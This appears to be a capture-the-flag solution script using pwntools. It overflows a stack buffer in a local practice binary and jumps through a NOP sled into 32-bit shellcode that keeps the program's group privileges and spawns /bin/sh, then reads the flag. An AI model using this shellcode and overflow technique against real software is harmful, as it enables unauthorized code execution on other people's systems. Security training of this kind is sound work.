from pwn import *
import os, re

context.arch = 'i386'

# Standard 32 bit shellcode from previous challenges
shellcode = asm('''
    .att_syntax
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f2f
    push $0x6e69622f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
''')

# Locate where the buffer lands
pattern = cyclic(1000)
io = process('./stack-ovfl-where-32-2')
io.sendline(b"41414141\n" + pattern)
io.wait()

# Find the address of the input
core = io.corefile
addrs = list(core.search(pattern))
stack_buffer_addr = [a for a in addrs if a >= 0x0804b000][0]

target_jump = stack_buffer_addr + 32

io = process('./stack-ovfl-where-32-2')

payload = hex(target_jump).encode() + b"\n" # Target address
payload += b"\x90"*200 # padding
payload += shellcode

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
